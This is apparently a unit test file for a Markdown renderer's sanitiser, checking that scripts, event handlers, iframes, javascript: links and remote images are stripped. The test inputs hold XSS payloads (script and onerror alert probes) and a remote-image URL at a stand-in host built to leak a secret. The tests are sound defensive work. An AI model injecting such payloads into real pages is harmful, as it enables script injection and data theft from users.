import { renderMarkdown } from './markdown';

describe('renderMarkdown', () => {
  it('renders basic Markdown', () => {
    const html = renderMarkdown('## Title\n\n- **bold** item\n- second');
    expect(html).toContain('<h2');
    expect(html).toContain('<strong>bold</strong>');
    expect(html).toContain('<li>');
  });

  it('strips scripts, event handlers and iframes', () => {
    const html = renderMarkdown('<script>alert(1)</script><img src=x onerror=alert(1)><iframe src="//evil"></iframe>ok');
    expect(html).not.toMatch(/<script|onerror|<iframe|<img/i);
    expect(html).toContain('ok');
  });

  it('blocks javascript: links and hardens real links', () => {
    expect(renderMarkdown('[x](javascript:alert(1))')).not.toContain('javascript:');
    const html = renderMarkdown('[docs](https://example.com)');
    expect(html).toContain('target="_blank"');
    expect(html).toContain('noopener');
  });

  it('removes remote images (exfiltration channel)', () => {
    expect(renderMarkdown('![x](https://evil.test/?q=secret)')).not.toContain('<img');
  });
});
